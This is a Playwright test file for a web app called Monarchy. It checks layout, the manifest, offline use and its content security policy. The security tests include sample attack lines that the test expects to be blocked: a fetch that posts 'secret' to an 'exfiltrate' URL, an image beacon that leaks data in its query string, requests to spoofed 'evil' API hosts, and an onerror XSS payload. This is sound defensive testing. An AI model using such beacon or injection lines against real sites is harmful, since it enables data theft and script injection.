import { expect, test } from '@playwright/test';
import { serializeCsp } from '../security/csp.ts';

test.describe('app shell', () => {
  test('loads on an iPhone-sized screen without errors', async ({ page }) => {
    const errors: string[] = [];
    page.on('pageerror', (error) => errors.push(error.message));
    page.on('console', (message) => {
      if (message.type() === 'error') errors.push(message.text());
    });

    await page.goto('./');
    await expect(page.getByRole('heading', { name: 'Monarchy' })).toBeVisible();
    // The version and storage status are in Settings.
    await page
      .getByRole('navigation', { name: 'Sections' })
      .getByRole('button', { name: 'Settings' })
      .click();
    await expect(page.getByTestId('version')).toHaveText(/^v\d+\.\d+\.\d+ · \w+/);
    await expect(page.getByTestId('persistence')).not.toBeEmpty();

    const overflows = await page.evaluate(
      () => document.documentElement.scrollWidth > document.documentElement.clientWidth,
    );
    expect(overflows, 'page scrolls horizontally').toBe(false);
    expect(errors).toEqual([]);
  });

  test('links a web app manifest so it can be installed', async ({ page, request }) => {
    await page.goto('./');
    const href = await page.locator('link[rel="manifest"]').getAttribute('href');
    expect(href).toBeTruthy();
    const manifest = (await (await request.get(href ?? '')).json()) as Record<string, unknown>;
    expect(manifest['display']).toBe('standalone');
    expect(manifest['name']).toBe('Monarchy');
  });
});

test.describe('security: content security policy', () => {
  test('the built page carries the exact policy from security/csp.ts', async ({ page }) => {
    await page.goto('./');
    const content = await page
      .locator('meta[http-equiv="Content-Security-Policy"]')
      .getAttribute('content');
    expect(content).toBe(serializeCsp());
  });

  test('blocks requests to any other origin', async ({ page, context }) => {
    // Anything that gets past the CSP reaches this route. It must stay empty.
    // (Aborting also guarantees the test never touches the real internet.)
    const reachedNetwork: string[] = [];
    await context.route(
      (url) => url.hostname !== 'localhost',
      (route) => {
        reachedNetwork.push(route.request().url());
        return route.abort();
      },
    );

    await page.goto('./');
    const result = await page.evaluate(async () => {
      const violations: string[] = [];
      document.addEventListener('securitypolicyviolation', (event) => {
        violations.push(event.violatedDirective);
      });
      const attempts = await Promise.allSettled([
        fetch('https://example.com/exfiltrate', { method: 'POST', body: 'secret' }),
        new Promise((resolve, reject) => {
          const img = new Image();
          img.onload = resolve;
          img.onerror = reject;
          img.src = 'https://example.com/pixel.png?d=secret';
        }),
      ]);
      // Violation events are dispatched asynchronously.
      await new Promise((resolve) => setTimeout(resolve, 100));
      return { statuses: attempts.map((a) => a.status), violations };
    });

    expect(result.statuses).toEqual(['rejected', 'rejected']);
    expect(result.violations).toEqual(expect.arrayContaining(['connect-src', 'img-src']));
    expect(reachedNetwork).toEqual([]);
  });
});

test.describe('security: the two allowed outside addresses and Trusted Types', () => {
  test('lets requests reach the Anthropic and OpenAI APIs, and nothing else', async ({
    page,
    context,
  }) => {
    // The route aborts everything, so the test never touches the real internet.
    const reached: string[] = [];
    await context.route(
      (url) => url.hostname !== 'localhost',
      (route) => {
        reached.push(new URL(route.request().url()).origin);
        return route.abort();
      },
    );
    await page.goto('./');
    const violations = await page.evaluate(async () => {
      const seen: string[] = [];
      document.addEventListener('securitypolicyviolation', (event) => {
        seen.push(event.blockedURI);
      });
      await Promise.allSettled([
        fetch('https://api.anthropic.com/v1/messages', { method: 'POST', body: '{}' }),
        fetch('https://evil.anthropic.com/v1/messages', { method: 'POST', body: '{}' }),
        fetch('http://api.anthropic.com/v1/messages', { method: 'POST', body: '{}' }),
        fetch('https://api.openai.com/v1/responses', { method: 'POST', body: '{}' }),
        fetch('https://evil.openai.com/v1/responses', { method: 'POST', body: '{}' }),
      ]);
      await new Promise((resolve) => setTimeout(resolve, 100));
      return seen;
    });
    expect([...reached].sort()).toEqual(['https://api.anthropic.com', 'https://api.openai.com']);
    expect(violations).toHaveLength(3);
  });

  test('refuses HTML strings in script sinks', async ({ page }) => {
    await page.goto('./');
    const blocked = await page.evaluate(() => {
      try {
        document.createElement('div').innerHTML = '<img src=x onerror=alert(1)>';
        return false;
      } catch (error) {
        return error instanceof TypeError;
      }
    });
    expect(blocked).toBe(true);
  });
});

test.describe('offline', () => {
  test('works offline after the first visit', async ({ page, context }) => {
    await page.goto('./');
    await page.evaluate(async () => {
      const registration = await navigator.serviceWorker.ready;
      return registration.active?.state;
    });
    // First visit installs the service worker; reload so it controls the page.
    await page.reload();
    await expect
      .poll(() => page.evaluate(() => navigator.serviceWorker.controller !== null))
      .toBe(true);

    await context.setOffline(true);
    await page.reload();
    await expect(page.getByRole('heading', { name: 'Monarchy' })).toBeVisible();
  });
});
